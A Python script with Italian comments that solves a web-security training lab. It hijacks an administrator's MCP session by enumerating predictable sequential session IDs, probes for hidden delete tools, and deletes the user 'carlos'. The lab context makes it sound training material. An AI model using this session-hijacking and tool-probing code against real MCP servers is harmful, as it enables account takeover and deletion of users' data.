#!/usr/bin/env python3
"""
LAB 5 — MCP session ID used for authentication

Obiettivo: eliminare l'utente carlos sfruttando session ID sequenziali e prevedibili.

Vulnerabilità: il server verifica il token solo durante initialize e si affida esclusivamente all'header
Mcp-Session-Id per le richieste successive. Essendo gli identificativi di sessione sequenziali,
è possibile individuare quello di un altro utente senza possederne le credenziali.

Uso:
    python lab5_session_id_auth.py https://<ID>.web-security-academy.net
    (opzione --range N: quanti ID verificare sotto il proprio, default 100)
"""

import argparse
import json
import re

import requests

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def parse_mcp(resp):
    """Estrae il payload JSON-RPC dalla risposta (JSON o SSE)."""
    text = resp.text
    data_lines = [l[5:].strip() for l in text.splitlines() if l.startswith("data:")]
    payload = data_lines[-1] if data_lines else text
    try:
        return json.loads(payload)
    except ValueError:
        return {"_raw": text}


def mcp(session, base, body, auth=None, sid=None):
    """Invia una richiesta JSON-RPC all'endpoint /mcp con eventuali header Authorization e Mcp-Session-Id."""
    headers = dict(MCP_HEADERS)
    if auth is not None:
        headers["Authorization"] = "Bearer " + auth
    if sid is not None:
        headers["Mcp-Session-Id"] = str(sid)
    resp = session.post(base + "/mcp", headers=headers, data=json.dumps(body))
    return resp, parse_mcp(resp)


def tool_text(parsed):
    """Restituisce il testo dei contenuti o l'errore JSON-RPC."""
    res = parsed.get("result")
    if res and "content" in res:
        return "\n".join(c.get("text", "") for c in res["content"])
    return json.dumps(parsed.get("error", parsed))


def web_login(session, base, username, password):
    """Esegue l'autenticazione web gestendo il token CSRF."""
    page = session.get(base + "/login").text
    m = re.search(r'name="csrf" value="([^"]+)"', page)
    if not m:
        raise RuntimeError("Token CSRF non trovato nella pagina di login")
    data = {"csrf": m.group(1), "username": username, "password": password}
    return session.post(base + "/login", data=data)


def read_api_key(session, base):
    """Estrae la API key dalla pagina /my-account dell'utente autenticato."""
    acct = session.get(base + "/my-account").text
    m = re.search(r"API Key is:\s*([A-Za-z0-9]{20,})", acct)
    if not m:
        raise RuntimeError("API key non trovata su /my-account (login fallito?)")
    return m.group(1)


def lab_status(session, base):
    """Verifica lo stato del laboratorio ('solved', 'notsolved', 'unknown')."""
    home = session.get(base + "/").text
    m = re.search(r"widgetcontainer-lab-status is-(solved|notsolved)", home)
    return m.group(1) if m else "unknown"


def rpc_initialize(rid=1):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "initialize",
        "params": {
            "protocolVersion": "2025-06-18",
            "capabilities": {},
            "clientInfo": {"name": "demo-exploit", "version": "1.0"},
        },
    }


def rpc_tools_list(rid=2):
    return {"jsonrpc": "2.0", "id": rid, "method": "tools/list", "params": {}}


def rpc_tools_call(name, arguments, rid=3):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "tools/call",
        "params": {"name": name, "arguments": arguments},
    }


def describe_tools(tools):
    """Formatta nome, descrizione e parametri dei tool per diagnostica di errore."""
    lines = []
    for t in tools:
        params = sorted((t.get("inputSchema") or {}).get("properties", {}).keys())
        lines.append(
            f"      - {t.get('name')!r}: {t.get('description', '')!r} params={params}"
        )
    return "\n".join(lines) if lines else "      (nessun tool nella lista)"


def find_tool(tools, keywords, required_params=None, any_of_params=None):
    """Seleziona il tool più adatto da tools/list per keyword e parametri richiesti.

    any_of_params accetta gruppi di nomi alternativi (almeno uno presente per gruppo).
    """
    keywords = [k.lower() for k in keywords]
    required_params = required_params or []
    any_of_params = any_of_params or []
    candidates = []
    for t in tools:
        name = (t.get("name") or "").lower()
        desc = (t.get("description") or "").lower()
        schema_params = set(
            (t.get("inputSchema") or {}).get("properties", {}).keys()
        )
        if required_params and not set(required_params).issubset(schema_params):
            continue
        if any_of_params and not all(
            schema_params & set(group) for group in any_of_params
        ):
            continue
        score = sum(2 for kw in keywords if kw in name) + sum(
            1 for kw in keywords if kw in desc
        )
        if score > 0 or (not keywords and (required_params or any_of_params)):
            candidates.append((score, t["name"]))
    if not candidates:
        raise RuntimeError(
            f"Nessun tool trovato per keyword={keywords} required_params={required_params} "
            f"any_of_params={any_of_params}.\n"
            f"    Tool disponibili ({len(tools)}):\n{describe_tools(tools)}"
        )
    candidates.sort(key=lambda c: c[0], reverse=True)
    best_score = candidates[0][0]
    best = sorted(name for score, name in candidates if score == best_score)
    if len(best) > 1:
        print(f"    [!] Più candidati ({best}), selezionato '{best[0]}'")
    return best[0]


def extract_tool_names(text):
    """Estrae nomi di tool in snake_case da testo libero (es. 'instructions' di initialize)."""
    return set(re.findall(r"\b[a-z][a-z0-9]*(?:_[a-z0-9]+)+\b", text or ""))


def error_signature(parsed, probed_name):
    """Normalizza una risposta tools/call (tipo, codice e messaggio) sostituendo il
    nome del tool con '<tool>', per confrontarla con la baseline di tool inesistente."""
    err = parsed.get("error")
    result = parsed.get("result")
    if err:
        kind, code = "error", err.get("code")
        msg = (err.get("message") or "").lower().replace(probed_name.lower(), "<tool>")
    elif result and result.get("isError"):
        kind, code = "isError", None
        msg = tool_text(parsed).lower().replace(probed_name.lower(), "<tool>")
    else:
        kind, code, msg = "ok", None, ""
    return (kind, code, msg)


def get_unknown_tool_baseline(session, base, sid):
    """Ricava la risposta tipica del server per un tool inesistente tramite nome fittizio."""
    bogus_name = "definitely_not_a_real_tool_zzz123"
    _, parsed = mcp(session, base, rpc_tools_call(bogus_name, {}, rid=98), sid=sid)
    return error_signature(parsed, bogus_name)


def probe_tool_exists(session, base, sid, name, baseline, probe_args=None):
    """Verifica con argomenti innocui se un tool nascosto è riconosciuto dal server."""
    _, parsed = mcp(session, base, rpc_tools_call(name, probe_args or {}, rid=99), sid=sid)
    return error_signature(parsed, name) != baseline


def find_tool_or_hidden(
    tools,
    instructions,
    keywords,
    required_params=None,
    any_of_params=None,
    probe=None,
    known_candidates=None,
):
    """Cerca un tool in tools/list; in alternativa nelle instructions o tramite probe."""
    try:
        return find_tool(tools, keywords, required_params, any_of_params)
    except RuntimeError as exc:
        visible_names = {t.get("name") for t in tools}

        hidden_names = extract_tool_names(instructions) - visible_names
        scored = sorted(
            hidden_names,
            key=lambda n: sum(2 for kw in keywords if kw in n.lower()),
            reverse=True,
        )
        scored = [n for n in scored if any(kw in n.lower() for kw in keywords)]
        if scored:
            print(f"    [*] Tool nascosto da instructions: '{scored[0]}'")
            return scored[0]

        if probe and known_candidates:
            for name in known_candidates:
                if name in visible_names:
                    continue
                if probe(name):
                    print(f"    [*] Tool nascosto confermato via probe: '{name}'")
                    return name

        raise RuntimeError(
            f"{exc}\n    Nessun nome plausibile nelle instructions "
            f"né tra i candidati verificati."
        ) from exc


def list_tools(session, base, api_key, sid):
    """Recupera i tool da tools/list provando in ordine sid, sid+auth e auth."""
    attempts = [
        ("sid", {"sid": sid}),
        ("sid+auth", {"sid": sid, "auth": api_key}),
        ("auth", {"auth": api_key}),
    ]
    last_raw = None
    for label, kwargs in attempts:
        resp, parsed = mcp(session, base, rpc_tools_list(), **kwargs)
        tools = parsed.get("result", {}).get("tools", [])
        if tools:
            return tools
        last_raw = (label, resp.status_code, parsed)
    label, status, _ = last_raw
    print(f"    [!] tools/list vuoto ({label}, HTTP {status})")
    return []


def account_username(session, base, sid, account_tool):
    """Restituisce lo username associato a Mcp-Session-Id tramite il tool di profilo, o None."""
    resp, parsed = mcp(
        session, base, rpc_tools_call(account_tool, {}, rid=9), sid=sid
    )
    if resp.status_code != 200:
        return None
    try:
        return json.loads(tool_text(parsed)).get("username")
    except (ValueError, AttributeError):
        return None


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 5 - session ID auth")
    ap.add_argument("url", help="URL base del lab")
    ap.add_argument("--user", default="wiener")
    ap.add_argument("--password", default="peter")
    ap.add_argument(
        "--range",
        type=int,
        default=100,
        help="quanti ID provare sotto il proprio (default 100)",
    )
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Passo 1: login web, recupero API key e inizializzazione della sessione MCP.
    web_login(s, base, args.user, args.password)
    api_key = read_api_key(s, base)

    resp, init_parsed = mcp(s, base, rpc_initialize(), auth=api_key)
    my_sid = resp.headers.get("Mcp-Session-Id")
    if my_sid is None:
        print("[!] Il server non ha restituito Mcp-Session-Id.")
        return
    my_sid = int(my_sid)
    print(f"[*] Login come '{args.user}', Mcp-Session-Id: {my_sid}")
    instructions = init_parsed.get("result", {}).get("instructions", "")

    # Passo 2: enumerazione dei tool e ricerca di quelli necessari (anche se nascosti).
    tools = list_tools(s, base, api_key, my_sid)
    print(f"[*] Tool esposti: {[t['name'] for t in tools]}")
    # Keyword specifiche per il tool di profilo, evitando termini generici come "user".
    account_tool = find_tool_or_hidden(
        tools, instructions, ["account", "profile", "whoami", "detail", "info"]
    )
    # Candidati noti usati come fallback solo se confermati da una probe non distruttiva.
    known_delete_candidates = [
        "delete_user", "remove_user", "delete_customer", "remove_customer",
        "ban_user", "delete_account",
    ]
    unknown_baseline = get_unknown_tool_baseline(s, base, my_sid)
    delete_tool = find_tool_or_hidden(
        tools,
        instructions,
        ["delete", "remove", "ban", "user", "account"],
        any_of_params=[["username", "user", "account_id", "id"]],
        # Passa un username inesistente anziché {} per evitare effetti collaterali
        # qualora il parametro fosse opzionale con default sull'utente corrente.
        probe=lambda name: probe_tool_exists(
            s, base, my_sid, name, unknown_baseline,
            probe_args={"username": "__probe_nonexistent_user__"},
        ),
        known_candidates=known_delete_candidates,
    )
    print(f"    tool individuati: account='{account_tool}', delete='{delete_tool}'")

    # Passo 3: verifica dell'autenticazione basata sul solo Mcp-Session-Id.
    me = account_username(s, base, my_sid, account_tool)
    bogus = account_username(s, base, 100000, account_tool)
    print(f"[*] Test auth solo sessione ({account_tool} senza Authorization):")
    print(f"    sid={my_sid} -> {me}")
    print(f"    sid=100000 -> {bogus}")

    # Passo 4: scansione a ritroso dei session ID per individuare quello di administrator.
    print(f"[*] Scansione session ID da {my_sid - 1} a {my_sid - args.range} ...")
    admin_sid = None
    for sid in range(my_sid - 1, my_sid - args.range - 1, -1):
        user = account_username(s, base, sid, account_tool)
        if user and user != args.user:
            print(f"    sid={sid} -> {user}")
        if user == "administrator":
            admin_sid = sid
            break

    if admin_sid is None:
        print("[!] Sessione 'administrator' non trovata — aumenta --range.")
        return
    print(f"[+] Sessione administrator trovata: sid={admin_sid}")

    # Passo 5: eliminazione dell'utente target impersonando l'amministratore via session ID.
    _, res = mcp(
        s,
        base,
        rpc_tools_call(delete_tool, {"username": "carlos"}, rid=4),
        sid=admin_sid,
    )
    print(f"[*] {delete_tool}('carlos') con sid={admin_sid} -> {tool_text(res)}")

    status = lab_status(s, base)
    if status == "solved":
        print("[+] carlos eliminato -> LAB 5 RISOLTO")
    else:
        print(f"[!] Stato lab: {status}")


if __name__ == "__main__":
    main()